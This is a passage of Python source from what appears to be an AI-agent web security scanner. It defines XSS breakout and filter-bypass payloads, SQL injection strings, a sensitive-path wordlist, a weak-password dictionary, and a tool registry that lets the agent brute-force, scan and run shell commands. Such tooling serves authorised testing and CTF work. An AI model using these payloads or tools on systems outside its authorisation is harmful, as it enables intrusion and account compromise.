        if in_comment:
            contexts.append({"context": "html_comment", "quote": "", "index": idx})
            continue
        if in_script:
            quote = _enclosing_quote(prefix[script_open:])
            contexts.append({
                "context": "js_string" if quote else "js_code",
                "quote": quote,
                "index": idx,
            })
            continue
        if in_style:
            contexts.append({"context": "css", "quote": "", "index": idx})
            continue
        if in_tag:
            attr_segment = prefix[tag_open:]
            quote = _enclosing_quote(attr_segment)
            tag_match = re.match(r"<\s*([a-zA-Z0-9]+)", attr_segment)
            tag_name = tag_match.group(1).lower() if tag_match else ""
            attrs = re.findall(r"([a-zA-Z-]+)\s*=", attr_segment)
            attr_name = attrs[-1].lower() if attrs else ""
            is_url = tag_name in {"a", "iframe", "frame", "embed", "object", "img",
                                  "script", "link", "form", "area", "base"} and attr_name in {
                                      "href", "src", "action", "data", "formaction", "background"}
            contexts.append({
                "context": "url_attribute" if is_url else "tag_attribute",
                "quote": quote,
                "index": idx,
            })
            continue
        contexts.append({"context": "html_text", "quote": "", "index": idx})
    return contexts


# Breakout payloads that only work in a specific reflection context.
XSS_CONTEXT_PAYLOADS: dict[str, list[tuple[str, str]]] = {
    "html_text": [
        ("<script>alert(1)</script>", "script tag"),
        ("<img src=x onerror=alert(1)>", "img onerror"),
        ("<svg/onload=alert(1)>", "svg onload"),
        ("<iframe src=javascript:alert(1)>", "iframe js scheme"),
        ("<body onload=alert(1)>", "body onload"),
    ],
    "tag_attribute": [
        ('" onmouseover=alert(1) x="', "double-quote breakout"),
        ("' onmouseover=alert(1) x='", "single-quote breakout"),
        (" onmouseover=alert(1) ", "unquoted breakout"),
        ('"><script>alert(1)</script>', "quote + tag breakout"),
    ],
    "url_attribute": [
        ("javascript:alert(1)", "javascript: scheme"),
        ('" onmouseover=alert(1) x="', "attribute breakout"),
    ],
    "js_string": [
        ("';alert(1);//", "single-quote JS breakout"),
        ('";alert(1);//', "double-quote JS breakout"),
        ("</script><script>alert(1)</script>", "script-tag close breakout"),
    ],
    "js_code": [
        (";alert(1);//", "JS statement breakout"),
        ("</script><script>alert(1)</script>", "script-tag close breakout"),
    ],
    "html_comment": [
        ("--><script>alert(1)</script>", "comment breakout"),
        ("--!><script>alert(1)</script>", "comment breakout (alt)"),
    ],
    "css": [
        ("</style><script>alert(1)</script>", "style breakout"),
    ],
}

# Tried when the raw payload comes back encoded/escaped (filter present).
XSS_BYPASS_PAYLOADS: list[tuple[str, str]] = [
    ("<ScRiPt>alert(1)</sCrIpT>", "case variation"),
    ("<script/xss src=//127.0.0.1/x.js>", "slash in tag name"),
    ("<svg/onload=alert(1)>", "svg onload"),
    ("<img src=x onerror=alert(1)>", "img onerror"),
    ("<details open ontoggle=alert(1)>", "details ontoggle"),
    ("<input autofocus onfocus=alert(1)>", "input autofocus"),
    ("<marquee onstart=alert(1)>", "marquee onstart"),
    ("<isindex type=image src=1 onerror=alert(1)>", "isindex"),
    ("<script>alert`1`</script>", "template literal"),
    ("<a href=javas&#99;ript:alert(1)>x</a>", "entity-encoded scheme"),
    ("<object data=javascript:alert(1)>", "object data"),
    ("<math><mtext><table><mglyph><style><!--</style><img src=x onerror=alert(1)>", "mXSS"),
]

# Client-side sources -> sinks: indicates a DOM XSS candidate.
DOM_XSS_SOURCES = [
    "location.hash", "location.search", "location.href", "document.URL",
    "document.documentURI", "document.referrer", "window.name",
    "document.cookie", "localStorage", "sessionStorage", "postMessage",
]
DOM_XSS_SINKS = [
    "innerHTML", "outerHTML", "insertAdjacentHTML", "document.write",
    "document.writeln", "eval(", "setTimeout(", "setInterval(", "Function(",
    "srcdoc", "location.assign", "location.replace", ".html(", "jQuery(",
]


# ---- Vulnerability Severity Calculator ----

def calc_severity(vuln_type: str, anomalies: list[str], has_impact: bool = False) -> str:
    """Calculate vulnerability severity based on type and evidence."""
    critical = {"sqli", "rce", "command_injection", "ssti", "ssrf_metadata", "xxe_file"}
    high = {"lfi", "xxe", "ssrf", "nosqli", "idor"}
    medium = {"xss", "csrf", "cors", "open_redirect"}
    low = {"missing_header", "cookie_flags", "info_disclosure"}
    vuln_lower = vuln_type.lower().replace(" ", "_")
    if any(c in vuln_lower for c in critical):
        return "critical"
    if any(h in vuln_lower for h in high):
        return "high" if has_impact else "medium"
    if any(m in vuln_lower for m in medium):
        return "medium"
    if any(l in vuln_lower for l in low):
        return "low"
    return "info"

def _action_to_mcp_args(action: "Action") -> dict[str, Any]:
    """Flatten an Action into MCP tool arguments (set, non-empty fields only)."""
    args: dict[str, Any] = {}
    for key in ("path", "method", "param_name", "message", "test_payload",
                "file_id", "search_query", "command", "wordlist", "ports",
                "headers", "params", "data", "json_data", "severity", "vuln_title"):
        value = getattr(action, key, None)
        if value not in (None, "", [], {}):
            args[key] = value
    return args


import sys
from ccode.macos_tools import MacOSToolsMixin
from ccode.terminal_tools import TerminalTools
from ccode.windows_tools import WindowsToolsMixin


class ToolRegistry(TerminalTools, WindowsToolsMixin, MacOSToolsMixin):
    def __init__(self, target: str, scope: Scope,
                 proxy_url: str = "", rate_limit_ms: int = 0,
                 mcp: Any = None, terminal_session_id: str | None = None,
                 sandbox_mode: str | None = None) -> None:
        self.target = target.rstrip("/") + "/"
        self.scope = scope
        self.proxy_url = proxy_url
        self.rate_limit_ms = rate_limit_ms
        self.terminal_session_id = terminal_session_id
        self.mcp = mcp  # optional McpManager / McpToolSelection: external MCP tools join the loop
        self.sandbox_mode = sandbox_mode
        self._last_request_time = 0.0
        self._rate_lock = asyncio.Lock()
        self._timing_baselines: dict[tuple[str, str, str], float] = {}
        self._get_cache: dict[tuple[str, int], tuple[float, httpx.Response]] = {}
        self.cookie_jar = httpx.Cookies()
        transport_kwargs: dict[str, Any] = {
            "limits": httpx.Limits(max_keepalive_connections=24, max_connections=64),
        }
        if self.rate_limit_ms > 0:
            transport_kwargs["event_hooks"] = {"request": [self._on_outgoing_request]}
        if proxy_url:
            transport_kwargs["proxy"] = proxy_url
        elif is_loopback_url(self.target):
            # Scanning your own lab must never leave through a system proxy.
            transport_kwargs["trust_env"] = False
        self.client = httpx.AsyncClient(follow_redirects=True, timeout=20, cookies=self.cookie_jar, **transport_kwargs)
        self.file_cache: dict[str, bytes] = {}
        self.vulnerabilities: list[Vulnerability] = []
        self.diff = DiffEngine()
        self._discovered_params: list[DiscoveredParam] = []
        self._common_paths = [
            "/", "/index.html", "/index.php", "/admin", "/api", "/backup",
            "/config", "/.git", "/robots.txt", "/sitemap.xml", "/secret",
            "/flag", "/flag.txt", "/admin.php", "/login", "/register",
            "/dashboard", "/uploads", "/files", "/debug", "/test",
            "/api/v1", "/api/v2", "/health", "/status", "/private",
            "/.htaccess", "/.env", "/database.sql", "/db.sql", "/backup.zip",
            "/console", "/actuator", "/swagger", "/docs", "/graphql",
            "/wp-admin", "/wp-login.php", "/.git/config", "/jenkins",
            "/phpinfo.php", "/info.php", "/adminer.php", "/phpmyadmin",
        ]
        self._sqli_payloads = [
            "' OR '1'='1", "' OR '1'='1'--", "' OR 1=1--",
            "' OR 1=1#", "admin'--", "' UNION SELECT NULL--",
            "' UNION SELECT 1,2,3--", "1' AND SLEEP(5)--",
        ]
        self._xss_payloads = [
            "<script>alert(1)</script>",
            "<img src=x onerror=alert(1)>",
            "<svg onload=alert(1)>",
            "';alert(1);//",
            "\"><script>alert(1)</script>",
        ]
        self._weak_users = ["admin", "test", "user", "root", "administrator"]
        self._weak_passwords = ["admin", "password", "123456", "admin123", "test", "root", "qwerty", "12345678"]

    def _office_suite_enabled(self) -> bool:
        """Respect disable status of the built-in 'office-suite' plugin across MCP & runtime."""
        mgr = None
        if self.mcp is not None:
            mgr = getattr(self.mcp, "manager", self.mcp)
        if mgr is None:
            mgr = _RUNTIME_SERVICES.get("mcp_manager")
        if mgr is not None:
            cfgs = getattr(mgr, "_configs", None)
            if isinstance(cfgs, dict) and "office-suite" in cfgs:
                return bool(cfgs["office-suite"].enabled)
        return True

    def _effective_sandbox_mode(self) -> str | None:
        if self.sandbox_mode:
            return str(self.sandbox_mode)
        req_var = _RUNTIME_SERVICES.get("active_request_var")
        if req_var is not None:
            try:
                req = req_var.get()
                if req is not None:
                    sb_mode = getattr(req, "sandbox_mode", None)
                    if sb_mode:
                        return str(sb_mode)
                    chat_mode = getattr(req, "mode", None)
                    if chat_mode == "ask":
                        return "chat_only"
                    if chat_mode == "plan":
                        return "read_only"
            except Exception:
                pass
        return None

    # ---- Tool Descriptions ----

    def descriptions(self) -> list[dict[str, Any]]:
        base = [
            {"tool": "http_request", "description": "Scoped HTTP request with full method/header/data control.", "args": {"path": "/path", "method": "GET|POST|PUT|DELETE|PATCH|OPTIONS|HEAD"}},
            {"tool": "directory_bruteforce", "description": "Brute force directories/files with built-in CTF wordlist.", "args": {"path": "/base", "wordlist": ["custom"]}},
            {"tool": "sql_injection_test", "description": "Test for SQL injection vulnerabilities on a parameter.", "args": {"path": "/page?id=1", "test_payload": "' OR '1'='1"}},
            {"tool": "weak_password_test", "description": "Scoped weak-password audit against HTTP Basic Auth or a discovered login form with a small built-in dictionary.", "args": {"path": "/"}},
            {"tool": "burp_weak_password_replay", "description": "Replay an uploaded Burp/raw HTTP login request with a small weak-password dictionary.", "args": {"file_id": "id"}},
            {"tool": "xss_test", "description": "Test for Cross-Site Scripting vulnerabilities.", "args": {"path": "/page?q=test"}},
            {"tool": "ssti_test", "description": "Test for Server-Side Template Injection (Jinja2/Twig/ERB).", "args": {"path": "/page?name=test", "param_name": "name"}},
            {"tool": "xxe_test", "description": "Test for XML External Entity injection.", "args": {"path": "/api/xml", "method": "POST"}},
            {"tool": "ssrf_test", "description": "Test for Server-Side Request Forgery.", "args": {"path": "/proxy?url=http://example.com", "param_name": "url"}},
            {"tool": "nosql_injection_test", "description": "Test for NoSQL injection (MongoDB operators).", "args": {"path": "/api/login", "method": "POST"}},
            {"tool": "parameter_fuzz", "description": "Fuzz common parameters on an endpoint.", "args": {"path": "/endpoint"}},
            {"tool": "secrets_scan", "description": "Scan response for leaked secrets/tokens/keys.", "args": {"path": "/"}},
            {"tool": "fingerprint", "description": "Identify technologies, frameworks, and server software.", "args": {"path": "/"}},
            {"tool": "waf_detect", "description": "Detect Web Application Firewall presence.", "args": {"path": "/"}},
            {"tool": "crawl_js", "description": "Crawl JS files for endpoints, keys, and internal hosts.", "args": {"path": "/"}},
            {"tool": "host_control", "description": "Execute a shell command on the local ccode host machine (desktop 'control computer' feature). Use with care.", "args": {"command": "ls -la"}},
            {"tool": "terminal_run", "description": "Run a command in the persistent local terminal. Working directory and shell state carry over between calls (cd is remembered), output includes exit code. Use this for exploration: ls, cat, grep, file, strings, python3 one-liners, git, curl to local services.", "args": {"command": "ls -la", "timeout": 120}},
            {"tool": "terminal_start", "description": "Start a long-running command in the background (e.g. a local dev server, listener, or log tail; set daemon=true for persistent dev servers). Returns a job_id; read output with terminal_logs and stop it with terminal_stop.", "args": {"command": "python3 -m http.server 9000", "daemon": False}},
            {"tool": "invoke_subagent", "description": "Spawn an isolated subagent with its own context window (roles: research=read-only exploration, browser=built-in browser web task, coder=scoped edits with optional Git worktree isolation, reviewer=read-only audit). Set wait=false to fan out up to 3 subagents in parallel and poll with subagent_status.", "args": {"subagent_type": "research", "role": "", "prompt": "Task goal and expected return format", "workspace": "inherit", "wait": True, "timeout": 180}},
            {"tool": "subagent_status", "description": "Inspect the status, progress steps, and output of a specific subagent (by subagent_id) or list all subagents in the current conversation.", "args": {"subagent_id": ""}},
            {"tool": "send_subagent_message", "description": "Send follow-up guidance to an existing subagent (resumes completed/stopped subagents in-place with accumulated context).", "args": {"subagent_id": "sa-xxxx", "message": "Follow-up instructions", "wait": True}},
            {"tool": "kill_subagent", "description": "Terminate a running subagent immediately by subagent_id.", "args": {"subagent_id": "sa-xxxx"}},
            {"tool": "browser_open", "description": "Open or navigate ccode's persistent Built-in Interactive Browser to a URL (cookies and logins persist across turns; auto-opens the side browser pane).", "args": {"url": "http://127.0.0.1:3000"}},
            {"tool": "browser_snapshot", "description": "Read the current Built-in Browser page URL, title, visible text, login/CAPTCHA flags, and interactive elements with [ref] IDs.", "args": {}},
            {"tool": "browser_click", "description": "Click an interactive element in the Built-in Browser by ref ID (from browser_snapshot), CSS selector, or viewport coordinates (x, y).", "args": {"ref": 1, "selector": "", "x": 0.0, "y": 0.0, "label": ""}},
            {"tool": "browser_type", "description": "Type text into an input element in the Built-in Browser (ref or selector). Refuses password fields so users enter credentials themselves.", "args": {"text": "query", "ref": 1, "selector": "", "clear": False, "submit": False, "label": ""}},
            {"tool": "browser_scroll", "description": "Scroll the current Built-in Browser page down or up by pixel amount (80-2000).", "args": {"direction": "down", "amount": 520}},
            {"tool": "browser_screenshot", "description": "Capture a PNG screenshot of the current Built-in Browser viewport and return its preview URL.", "args": {}},
            {"tool": "browser_delegate", "description": "Delegate a multi-step web browsing workflow to ccode's dedicated Browser Subagent (handles snapshot-plan-act loops and login/CAPTCHA handoff automatically).", "args": {"prompt": "Web task goal", "url": ""}},
            {"tool": "computer_use_task", "description": "Execute a desktop GUI observation or interaction task via ccode Computer Use (macOS/Windows foreground window capture, visual click/type/scroll with safety approvals).", "args": {"prompt": "Desktop task goal"}},
            {"tool": "tool_output_read", "description": "Read archived tool output in this conversation. Start at offset 0 and continue with next_offset until null. Offsets count characters. Never claim omitted pages were read.", "args": {"log_id": "output-id", "offset": 0}},
            {"tool": "terminal_logs", "description": "Read the collected output of a background terminal job.", "args": {"job_id": "abc12345", "timeout": 120}},
            {"tool": "terminal_stop", "description": "Stop a background terminal job (TERM by default, KILL/INT supported).", "args": {"job_id": "abc12345", "signal": "TERM"}},
            {"tool": "terminal_list", "description": "Show shell SESSION status only: cwd, recent commands, pending approvals, running jobs. This does NOT list directory contents — to list files use terminal_run with e.g. 'ls -la ~/Desktop'.", "args": {}},
            {"tool": "terminal_tools", "description": "Inventory of CLI tools installed on this host (nmap, sqlmap, nuclei, ffuf, python3, git, jq…) plus the current cwd and shell.", "args": {}},
            {"tool": "host_info", "description": "Gather local host system info: OS, hostname, user, interfaces, disk, memory.", "args": {}},
            {"tool": "host_file_read", "description": "Read a local file on the ccode host machine (text preview).", "args": {"path": "/etc/hosts"}},
            {"tool": "project_file_search", "description": "Search text across UTF-8 files in the selected project and return matching path:line snippets. Prefer this before reading files so you only load relevant code.", "args": {"query": "def main", "path": "."}},
            {"tool": "project_file_outline", "description": "Extract a compact symbol outline (classes, functions, headings and exact line numbers) plus total line count for a project file. Prefer this before reading large files.", "args": {"path": "src/main.py"}},
            {"tool": "project_file_read", "description": "Read a UTF-8 project file (supports streaming line-range slicing via start_line/end_line even for large files >1 MiB, or legacy offset paging) and return its sha256 for patching.", "args": {"path": "src/main.py", "start_line": 1, "end_line": 120, "offset": 0}},
            {"tool": "project_file_patch", "description": "Edit only selected portions of an existing project file. Supply current expected_sha256 and ordered edits with old_text/new_text; each old_text must match exactly once. All edits succeed atomically or none are written. Prefer this for existing large files.", "args": {"path": "src/main.py", "edits": [{"old_text": "old code", "new_text": "new code"}], "expected_sha256": ""}},
            {"tool": "project_file_write", "description": "Create or replace a UTF-8 file within the selected project. For an existing file supply expected_sha256 from project_file_read. Creates parent folders; rejects conflicts and paths outside the project.", "args": {"path": "src/main.py", "content": "print('hello')", "expected_sha256": ""}},
            {"tool": "host_folder_read", "description": "Recursively read a whole local folder, including text files in subdirectories. Returns a bounded page and next_offset; continue with offset until no next page. Reports exclusions and limits. Use for understanding a project or reading a folder.", "args": {"path": ".", "offset": 0}},
            {"tool": "host_file_list", "description": "List directory contents on the local ccode host machine.", "args": {"path": "."}},
            {"tool": "port_scan", "description": "Scan common ports on the target host.", "args": {"ports": [80,443,8080,22,3306]}},
            {"tool": "cors_test", "description": "Test CORS misconfiguration.", "args": {"path": "/"}},
            {"tool": "csrf_check", "description": "Check CSRF protections.", "args": {"path": "/login"}},
            {"tool": "headers_analyze", "description": "Analyze security headers.", "args": {"path": "/"}},
            {"tool": "cookie_analyze", "description": "Check cookie security attributes.", "args": {"path": "/"}},
            {"tool": "command_injection_test", "description": "Test for OS command injection.", "args": {"path": "/cmd?ip=127.0.0.1", "param_name": "ip"}},
            {"tool": "lfi_test", "description": "Test for Local File Inclusion.", "args": {"path": "/view?file=index", "param_name": "file"}},
            {"tool": "rce_test", "description": "Test for Remote Code Execution.", "args": {"path": "/eval"}},
            {"tool": "subdomain_guess", "description": "Guess common subdomains.", "args": {}},
            {"tool": "analyze_file", "description": "Analyze uploaded file header and type.", "args": {"file_id": "id"}},
            {"tool": "list_strings", "description": "Extract printable strings from file.", "args": {"file_id": "id"}},
            {"tool": "search_string", "description": "Search strings in uploaded file.", "args": {"file_id": "id", "search_query": "keyword"}},
            {"tool": "generate_report", "description": "Generate SRC vulnerability report.", "args": {}},
            {"tool": "discover_params", "description": "Parse HTML forms, links, and JS to discover all input parameters on a page.", "args": {"path": "/"}},
            {"tool": "run_sqlmap", "description": "Launch sqlmap against a specific URL for deep SQLi verification.", "args": {"path": "/page?id=1"}},
            {"tool": "run_nuclei", "description": "Run Nuclei templates for comprehensive vulnerability scanning.", "args": {}},
            {"tool": "run_external_dirscan", "description": "Use ffuf for high-speed directory bruteforce.", "args": {}},
            {"tool": "view_session", "description": "View current session cookies stored in the cookie jar.", "args": {}},
            {"tool": "clear_session", "description": "Clear all session cookies (logout).", "args": {}},
            {"tool": "analyze_image", "description": "Analyze uploaded image for EXIF metadata, GPS, steganography, hidden data.", "args": {"file_id": "id"}},
            {"tool": "analyze_document", "description": "Parse and analyze an uploaded Word (.docx/.docm), Excel (.xlsx/.xlsm), PDF, or CSV/TSV file. Extracts text, metadata, macros, hidden sheets/text, embedded objects, hyperlinks and IOCs (URLs/IPs/emails/domains).", "args": {"file_id": "id"}},
            {"tool": "note", "description": "Record observation.", "args": {"message": "text"}},
            {"tool": "finish", "description": "Stop the scan.", "args": {"message": "summary"}},
        ]
        if self._office_suite_enabled():
            try:
                from ccode.office_suite import OFFICE_TOOL_DEFS
                base.extend({"tool": d["tool"], "description": d["description"], "args": dict(d["args"])} for d in OFFICE_TOOL_DEFS)
            except Exception:
                pass
        if os.name == "nt":
            base.extend([
                {"tool": "win_system_info", "description": "Get live Windows system telemetry: OS, uptime, CPU cores & usage %, RAM used/total, disk drives, IPv4 addresses.", "args": {}},
                {"tool": "win_window_list", "description": "List visible Windows desktop windows with HWND, PID, process name, bounds and active/minimized state.", "args": {"query": ""}},
                {"tool": "win_window_control", "description": "Control a Windows desktop window: focus, minimize, maximize, restore, close, or move/resize by query or hwnd.", "args": {"action": "focus|minimize|maximize|restore|close|move", "query": "Notepad", "hwnd": 0, "x": 100, "y": 100, "width": 1200, "height": 800}},
                {"tool": "win_process_list", "description": "List running Windows processes sorted by memory usage (PID, name, RAM MB, CPU, window title).", "args": {"query": ""}},
                {"tool": "win_process_kill", "description": "Terminate a non-critical Windows user process by PID or process name.", "args": {"pid": 0, "query": "notepad"}},
                {"tool": "win_open", "description": "Open a Windows app (notepad, calc, explorer, taskmgr, settings), file, folder, URL, open a file with a specific app (e.g. app='notepad'), or reveal a path in Explorer (reveal=true).", "args": {"path": "notepad", "app": "", "reveal": False}},
                {"tool": "win_clipboard", "description": "Read or write UTF-8 text on the Windows clipboard (action='get' or 'set').", "args": {"action": "get|set", "content": ""}},
                {"tool": "win_screenshot", "description": "Capture the Windows desktop or a specific window (optional hwnd) as a PNG image.", "args": {"hwnd": 0}},
                {"tool": "win_notify", "description": "Display a native Windows desktop notification toast/balloon.", "args": {"title": "ccode", "message": "任务已完成"}},
                {"tool": "win_input", "description": "Send Windows mouse (move/click/double_click/right_click) or keyboard (hotkey/type) input.", "args": {"action": "click|hotkey|type|move", "keys": "ctrl+c", "content": "", "x": 0, "y": 0}},
                {"tool": "win_network_services", "description": "Inspect Windows listening TCP ports with owning processes and Windows services.", "args": {"query": ""}},
            ])
        elif sys.platform == "darwin":
            base.extend([
                {"tool": "mac_system_info", "description": "Get live macOS system telemetry: OS, uptime, CPU cores & usage %, RAM used/total, disk volumes, IPv4 addresses.", "args": {}},
                {"tool": "mac_window_list", "description": "List visible macOS desktop windows and running GUI apps with PID, app name, bounds and active state.", "args": {"query": ""}},
                {"tool": "mac_window_control", "description": "Control a macOS desktop window/app: focus, minimize, maximize, restore, close, or move/resize by query or hwnd.", "args": {"action": "focus|minimize|maximize|restore|close|move", "query": "Finder", "hwnd": 0, "x": 100, "y": 100, "width": 1200, "height": 800}},
                {"tool": "mac_process_list", "description": "List running macOS processes sorted by memory usage (PID, name, RAM MB, CPU).", "args": {"query": ""}},
                {"tool": "mac_process_kill", "description": "Terminate a non-critical macOS user process by PID or process name.", "args": {"pid": 0, "query": "TextEdit"}},
                {"tool": "mac_open", "description": "Open a macOS app (textedit, calc, finder, activity, settings, terminal), file, folder, URL, or reveal a path in Finder (reveal=true).", "args": {"path": "finder", "reveal": False}},
                {"tool": "mac_clipboard", "description": "Read or write UTF-8 text on the macOS clipboard (action='get' or 'set').", "args": {"action": "get|set", "content": ""}},
                {"tool": "mac_screenshot", "description": "Capture the macOS desktop as a PNG image.", "args": {}},
                {"tool": "mac_notify", "description": "Display a native macOS desktop notification.", "args": {"title": "ccode", "message": "任务已完成"}},
                {"tool": "mac_network_services", "description": "Inspect macOS listening TCP ports with owning processes and launchctl services.", "args": {"query": ""}},
            ])
        # External MCP tools join the advertised set (mcp__<server>__<tool>).
        # Skip built-in office-suite duplicates since the same 7 tools are already advertised directly.
        if self.mcp is not None:
            try:
                base.extend(
                    t for t in self.mcp.tool_descriptions()
                    if t.get("server") != "office-suite"
                )
            except Exception:
                pass
        return base

    # ---- Execute Dispatch ----

    def _tool_output_read(self, action: Action) -> ToolResult:
        from ccode.output_logs import OutputLogs
        res = OutputLogs(self.terminal.audit_path.parent, self.terminal.session_id).read(action.log_id or '', action.offset)
        text = res.pop('output')
        if res.get('limited'):
            text += '\n[归档达到单条容量上限；此日志不是完整输出。]'
        ok = res.pop('ok')
        return ToolResult(ok=ok, output=text, metadata=res)

    def _office_tool(self, action: Action) -> ToolResult:
        if not self._office_suite_enabled():
            return ToolResult(ok=False, output="Office Suite plugin ('office-suite') is disabled.")
        from ccode.office_suite import execute_office_tool
        payload = action.model_dump(exclude_none=True)
        payload.pop("tool", None)
        payload.pop("reason", None)
        try:
            res = execute_office_tool(action.tool, payload)
        except Exception as exc:
            return ToolResult(ok=False, output=f"办公工具 {action.tool} 执行失败：{_err_text(exc)}")
        return ToolResult(
            ok=bool(res.get("ok")),
            output=str(res.get("output") or ""),
            metadata=res.get("metadata") if isinstance(res.get("metadata"), dict) else {},
        )

    def _office_word_create(self, action: Action) -> ToolResult:
        return self._office_tool(action)

    def _office_word_edit(self, action: Action) -> ToolResult:
        return self._office_tool(action)

    def _office_excel_create(self, action: Action) -> ToolResult:
        return self._office_tool(action)

    def _office_ppt_create(self, action: Action) -> ToolResult:
        return self._office_tool(action)

    def _office_pdf_create(self, action: Action) -> ToolResult:
        return self._office_tool(action)

    def _office_pdf_edit(self, action: Action) -> ToolResult:
        return self._office_tool(action)

    def _office_read(self, action: Action) -> ToolResult:
        return self._office_tool(action)

    def _office_excel_analyze(self, action: Action) -> ToolResult:
        return self._office_tool(action)

    def _office_excel_edit(self, action: Action) -> ToolResult:
        return self._office_tool(action)

    def _office_ppt_edit(self, action: Action) -> ToolResult:
        return self._office_tool(action)

    def _office_batch_compare(self, action: Action) -> ToolResult:
        return self._office_tool(action)

    def _office_batch_ocr(self, action: Action) -> ToolResult:
        return self._office_tool(action)

    def _office_text_export(self, action: Action) -> ToolResult:
        return self._office_tool(action)

    def _office_image_edit(self, action: Action) -> ToolResult:
        return self._office_tool(action)

    def _office_preview_diff(self, action: Action) -> ToolResult:
        return self._office_tool(action)

    async def execute(self, action: Action) -> ToolResult:
        from ccode.subagents.control import checkpoint
        await checkpoint(before_action=True)
        from ccode.project_files import project_root
        is_mcp_tool = action.tool.startswith("mcp__") and self.mcp is not None and (
            self.mcp.has_tool(action.tool)
            or (hasattr(self.mcp, "known_elsewhere") and self.mcp.known_elsewhere(action.tool))
        )
        if project_root.get() and not is_mcp_tool:
            try:
                action = validate_project_action(action.model_dump(exclude_unset=True))
            except ValueError as exc:
                return ToolResult(ok=False, output=str(exc))
        tool_map: dict[str, Any] = {
            "tool_output_read": self._tool_output_read,
            "http_request": self._http_request,
            "directory_bruteforce": self._directory_bruteforce,
            "sql_injection_test": self._sql_injection_test,
            "weak_password_test": self._weak_password_test,
            "burp_weak_password_replay": self._burp_weak_password_replay,
            "xss_test": self._xss_test,
            "ssti_test": self._ssti_test,
            "xxe_test": self._xxe_test,
            "ssrf_test": self._ssrf_test,
            "nosql_injection_test": self._nosql_injection_test,
            "parameter_fuzz": self._parameter_fuzz,
            "secrets_scan": self._secrets_scan,
            "fingerprint": self._fingerprint,
            "waf_detect": self._waf_detect,
            "crawl_js": self._crawl_js,
            "host_control": self._host_control,
            "terminal_run": self._terminal_run,
            "terminal_start": self._terminal_start,
            "terminal_logs": self._terminal_logs,
            "terminal_stop": self._terminal_stop,
            "terminal_list": self._terminal_list,
            "terminal_tools": self._terminal_tools,
            "host_info": self._host_info,
            "host_file_read": self._host_file_read,
            "host_file_list": self._host_file_list,
            "host_folder_read": self._host_folder_read,
            "project_file_search": self._project_file_search,
            "project_file_outline": self._project_file_outline,
            "project_file_read": self._project_file_read,
            "project_file_write": self._project_file_write,
            "project_file_patch": self._project_file_patch,
            "open_folder": self._host_folder_read,
            "port_scan": self._port_scan,
            "cors_test": self._cors_test,
            "csrf_check": self._csrf_check,
            "headers_analyze": self._headers_analyze,
            "cookie_analyze": self._cookie_analyze,
            "command_injection_test": self._command_injection_test,
            "lfi_test": self._lfi_test,
            "rce_test": self._rce_test,
            "subdomain_guess": self._subdomain_guess,
            "analyze_image": self._analyze_image,
            "analyze_document": self._analyze_document,
            "analyze_file": self._analyze_file,
            "list_strings": self._list_strings,
            "search_string": self._search_string,
                        "generate_report": self._generate_report,
            "discover_params": self._discover_params,
            "run_sqlmap": self._run_sqlmap,
            "run_nuclei": self._run_nuclei,
            "run_external_dirscan": self._run_external_dirscan,
            "note": lambda a: ToolResult(ok=True, output=a.message or ""),
            "view_session": self._view_session,
            "clear_session": self._clear_session,
            "win_system_info": self._win_system_info,
            "win_window_list": self._win_window_list,
            "win_window_control": self._win_window_control,
            "win_process_list": self._win_process_list,
            "win_process_kill": self._win_process_kill,
            "win_open": self._win_open,
            "win_clipboard": self._win_clipboard,
            "win_screenshot": self._win_screenshot,
            "win_notify": self._win_notify,
            "win_input": self._win_input,
            "win_network_services": self._win_network_services,
            "mac_system_info": self._mac_system_info,
            "mac_window_list": self._mac_window_list,
            "mac_window_control": self._mac_window_control,
            "mac_process_list": self._mac_process_list,
            "mac_process_kill": self._mac_process_kill,
            "mac_open": self._mac_open,
            "mac_clipboard": self._mac_clipboard,
            "mac_screenshot": self._mac_screenshot,
            "mac_notify": self._mac_notify,
            "mac_network_services": self._mac_network_services,
            "office_word_create": self._office_tool,
            "office_word_edit": self._office_tool,
            "office_excel_create": self._office_tool,
            "office_excel_analyze": self._office_tool,
            "office_excel_edit": self._office_tool,
            "office_ppt_create": self._office_tool,
            "office_ppt_edit": self._office_tool,
            "office_pdf_create": self._office_tool,
            "office_pdf_edit": self._office_tool,
            "office_read": self._office_tool,
            "office_batch_compare": self._office_tool,
            "office_batch_ocr": self._office_tool,
            "office_text_export": self._office_tool,
            "office_image_edit": self._office_tool,
            "office_preview_diff": self._office_tool,
            "invoke_subagent": self._invoke_subagent,
            "subagent_status": self._subagent_status,
            "send_subagent_message": self._send_subagent_message,
            "kill_subagent": self._kill_subagent,
            "browser_open": self._browser_open,
            "browser_snapshot": self._browser_snapshot,
            "browser_click": self._browser_click,
            "browser_type": self._browser_type,
            "browser_scroll": self._browser_scroll,
            "browser_screenshot": self._browser_screenshot,
            "browser_delegate": self._browser_delegate,
            "computer_use_task": self._computer_use_task,
        }
        handler = tool_map.get(action.tool)
        if handler is None:
            # Not a built-in: try the MCP manager before giving up.
            if self.mcp is not None and self.mcp.has_tool(action.tool):
                mcp_args = _action_to_mcp_args(action)
                # MCP scan tools take the target in their arguments (the Action
                # model carries path/params, not target); inject ours.
                mcp_args["target"] = self.target
                eff_sandbox = self._effective_sandbox_mode()
                try:
                    sig = inspect.signature(self.mcp.call_tool)
                    if "sandbox_mode" in sig.parameters:
                        mcp_result = await self.mcp.call_tool(action.tool, mcp_args, sandbox_mode=eff_sandbox)
                    else:
                        mcp_result = await self.mcp.call_tool(action.tool, mcp_args)
                except Exception as exc:
                    return ToolResult(
                        ok=False,
                        output=f"MCP plugin error ({action.tool}): {_err_text(exc)}",
                        metadata={"mcp_error": True},
                    )
                if not isinstance(mcp_result, dict):
                    return ToolResult(ok=False, output=f"MCP plugin returned invalid payload for {action.tool}")
                return self._archive_output(action, ToolResult(ok=bool(mcp_result.get("ok", False)), output=str(mcp_result.get("output", "")), metadata=mcp_result.get("metadata", {}) if isinstance(mcp_result.get("metadata"), dict) else {}))
            if action.tool == "finish":
                return ToolResult(ok=True, output=action.message or "finished")
            # The tool exists on a connected plugin that this run did not
            # select — say so, so the model stops reaching for it.
            if self.mcp is not None and hasattr(self.mcp, "known_elsewhere") and self.mcp.known_elsewhere(action.tool):
                return ToolResult(ok=False, output=f"Plugin tool not selected for this run: {action.tool}")
            return ToolResult(ok=False, output=f"Unknown or unavailable tool: {action.tool}")
        # Run synchronous filesystem/CPU handlers on FastAPI's worker threadpool
        # so they never stall the asyncio event loop.
        if inspect.iscoroutinefunction(handler):
            result = await handler(action)
        elif action.tool == "note":
            result = handler(action)
        else:
            result = await asyncio.to_thread(handler, action)
        if inspect.isawaitable(result):
            result = await result
        return self._archive_output(action, result)

